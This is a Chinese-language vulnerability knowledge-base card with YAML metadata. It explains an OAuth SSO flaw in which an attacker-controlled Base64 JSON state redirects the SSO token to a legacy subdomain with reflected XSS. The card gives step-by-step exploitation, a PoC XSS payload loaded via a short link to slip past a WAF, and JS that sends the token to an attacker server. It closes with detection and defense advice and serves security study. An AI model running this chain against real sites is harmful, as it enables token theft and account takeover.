---
id: web-generic-oauth-state-json-oauthredirecturl-sso-token-xss-redirect
title: OAuth SSO state 为可解析 Base64 JSON 且服务端按其中 oauthRedirectUrl 回跳：借登录 redirectUrl 通配子域与遗留子域 XSS 窃取第三方 SSO 令牌接管账号
type: scenario
domain: web
path: web/generic/oauth
technique: oauth-state-json-oauthredirecturl-sso-token-redirect
tags:
- web
- oauth
- state
- sso
- redirect
- xss
- token-theft
- account-takeover
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1372
  verified_at: '2026-12-18T17:44:43+08:00'
  notes: 已对照原文全文与全部 14 张图核对：state 为 Base64 JSON（isPopup/isCreateFlow/isWeb/oauthRedirectUrl 等）、第三方带 code+state 回 accounts 后按 state.oauthRedirectUrl 附 extLoginState 回跳、遗留子域 SearchName 反射型 XSS、登录 redirectUrl 只放行主域后缀任意子域、JS 截取 extLoginState 并 POST code&type=Facebook、短链绕 WAF 均与原文/截图一致；已将原文真实厂商名与域名泛化为 aaa.com / stats.aaa.com / <game> / <product>（卡片不含真实公司名、报告单位与作者名）。原文无版本号与 CVE，未设 affected_versions。未验证点：未复现，原文未给修复细节。
url: /docs/web/generic/oauth/web-generic-oauth-state-json-oauthredirecturl-sso-token-xss-redirect/
draft: false
kb_aliases:
- state oauthRedirectUrl
- SSO state 回跳可控
- SSO state 回跳子域 XSS
- state Base64 JSON 重定向
- SSO 令牌 fragment 窃取
- 旧子域 XSS 窃取 OAuth 令牌
---

## 一句话结论

通用 SSO 登录把 `state` 做成客户端可构造的 Base64 JSON（含 `oauthRedirectUrl`、`client_id`、`productName` 等键），服务端完成第三方 SSO 后不校验 `state` 就按其中的 `oauthRedirectUrl` 把 SSO 令牌随 URL fragment 302 回跳；攻击者把 `oauthRedirectUrl` 指向主域下存在反射型 XSS 的遗留子域页面（登录入口 `redirectUrl` 同样只校验 `*.主域` 后缀、放行任意子域），XSS 页从 `location` 取走 `extLoginState` 令牌并外带，即可用该第三方 OAuth 令牌登录受害者账号。

## 原理

- **state 被当作可写配置**：OAuth/SSO 的 `state` 本应是不透明随机值、服务端存储并与浏览器会话比对。该 SSO 的 `state` 是 Base64 编码 JSON，含 `isPopup`/`isCreateFlow`/`isWeb`/`oauthRedirectUrl`/`client_id`/`productName`，服务端完成 SSO 后直接把 `oauthRedirectUrl` 当回跳地址使用。
- **回跳目标可控 + 令牌随 URL 送出**：accounts 服务端拿到第三方（如 Facebook）返回的 `code` 与攻击者构造的 `state` 后向其 SSO 接口完成认证，再把 SSO 令牌（`extLoginState`）拼在回跳 URL 的 fragment 里 302 到 `oauthRedirectUrl`。fragment 不发往服务器，但落地页 JS 能读到。
- **为什么需要主域内页面**：登录入口 `accounts.aaa.com/login` 的 `redirectUrl` 参数只放行任意 `*.aaa.com` 子域，回跳落点须在主域内；于是选遗留子域 `stats.aaa.com` 的反射型 XSS（`index.php?stats=maps&SearchName="><script src=...></script>`）。该子域与 accounts 同站，CORS 也放行 `*.aaa.com`，XSS 页可带用户 cookie 请求 SSO 接口。
- **同域 XSS 走第三方 OAuth 弹窗 → 令牌落回 XSS 页**：XSS 页 `window.open` Facebook OAuth（`redirect_uri=https://accounts.aaa.com/OAuthAuthorized`，`state` 的 `oauthRedirectUrl` 指回 XSS 页）；受害者已登录 Facebook，授权后 Facebook 带 `code`+`state` 回 accounts；accounts 再带 SSO 令牌 302 回 XSS 页；XSS 从 `window.location.href` 截取 `extLoginState` 之后的内容，POST 给攻击者服务器（`code=...&type=Facebook`）。
- **WAF 小绕过**：长的 `<script src=...>` payload 被 WAF 拦，把 src URL 换成短链（如 bit.ly）缩短长度即通过。

## 触发条件

- 目标 SSO 的 `state` 是可解析结构（Base64 JSON 等）且服务端据此决定回跳地址；
- 登录入口 `redirectUrl` 只校验 `*.主域` 后缀（放行任意子域），且主域下存在可执行 JS 的遗留子域页面（反射型 XSS 等）；
- 受害者已登录第三方 SSO 提供商（如 Facebook 等第三方 OAuth 提供商）且会点击攻击者构造的链接。

## 利用步骤

1. 枚举目标遗留子域，找反射型 XSS（本例为 `stats.aaa.com` 的 SearchName 搜索框）。
2. 构造登录链接：`https://accounts.aaa.com/login?productName=...&lang=en_US&redirectUrl=<指向 XSS 页的 URL>&client_id=<合法 client>&noHostRedirect=true`，受害者走登录流程后落到 XSS 页。
3. XSS 页 JS 打开第三方 OAuth 弹窗：`redirect_uri=https://accounts.aaa.com/OAuthAuthorized`、`state=base64(JSON: oauthRedirectUrl=XSS页, client_id, productName, isPopup, isCreateFlow, isWeb)`、`response_type=code`。
4. 第三方带 `code`+`state` 回 accounts；accounts 认证后把 SSO 令牌附在 fragment 302 回 `state.oauthRedirectUrl`（XSS 页）。
5. XSS 页读 `window.location.href` 中 `extLoginState` 之后的内容，POST 到攻击者服务器。
6. 攻击者拿该令牌登录受害者账号（账户接管）。

## PoC

```text
# state（Base64 前）
{"isPopup":"true","isCreateFlow":"true","isWeb":"true",
 "oauthRedirectUrl":"http://stats.aaa.com/index.php?stats=maps&SearchName=%22%3e%3cscript%20src='%2f%2fbit.ly%2f2QlSHBO'%3e%3c%2fscript%3e%2f#%2f",
 "client_id":"<client_id>","productName":"<product>"}

# 第三方 OAuth 弹窗
https://www.facebook.com/dialog/oauth?client_id=<app_id>
  &redirect_uri=https://accounts.aaa.com/OAuthAuthorized
  &state=<上面的 base64>&response_type=code&display=popup

# XSS 页读取 fragment 并外带
var fb = window.location.href.substr(window.location.href.indexOf('extLoginState') + 14);
post_code(fb, "Facebook");   // POST https://<attacker>/...  body: code=<token>&type=Facebook
```

原文日志确认攻击者服务器收到 `POST /<game>/savecode.php`，body 为 `code=<长串令牌>&type=Facebook`，Origin 指向 stats.aaa.com。

## 变体与关联

- 同族：state 为可解析 JSON 且从中读回跳/服务地址导致授权码外发，见 [[web-generic-oauth-state-json-hassurl-code-leak]]（客户端 JS 按 state 里的 hassUrl POST code）；本卡是服务端 302 按其 `oauthRedirectUrl` 回跳 + 靠主域 XSS 读 fragment。
- 子域白名单放行类：[[web-generic-oauth-subdomain-redirect-uri-referer-code-leak]]（Referer 泄露）、[[web-generic-oauth-arbitrary-redirect-uri-code-theft]]（redirect_uri 完全未校验）。
- 登录 redirect 参数夹带令牌：[[web-generic-open-redirect-login-redirect-param-jwt-token-leak-ato]]。
- 前置：登录 `redirectUrl` 只按主域后缀放行任意子域 + 遗留子域反射型 XSS，可参考 [[web-generic-xss-document-domain-relaxation-subdomain-xss-escalation]]。
- 边界：state 由服务端生成并与会话绑定、回跳 URL 精确白名单、子域治理严格（无遗留子域）/统一退出时本链不成立。

## 检测与防御

- 检测：state 解码后出现非白名单域名或与请求会话不匹配；accounts 域向非白名单子域 302 且 URL 携带令牌（fragment）；遗留子域出现反射型 XSS；OAuth 弹窗由非 accounts 源发起；SSO 令牌在异常 IP 使用。
- 防御：`state` 用 CSPRNG 随机值且服务端与会话绑定校验，绝不从 state 读取回跳地址；`redirectUrl`/`redirect_uri` 做完整 URL 精确白名单而非 `*.域`；治理下线遗留子域，全站 XSS 编码 + CSP；令牌改用一次性短时效 code（配合 PKCE）。
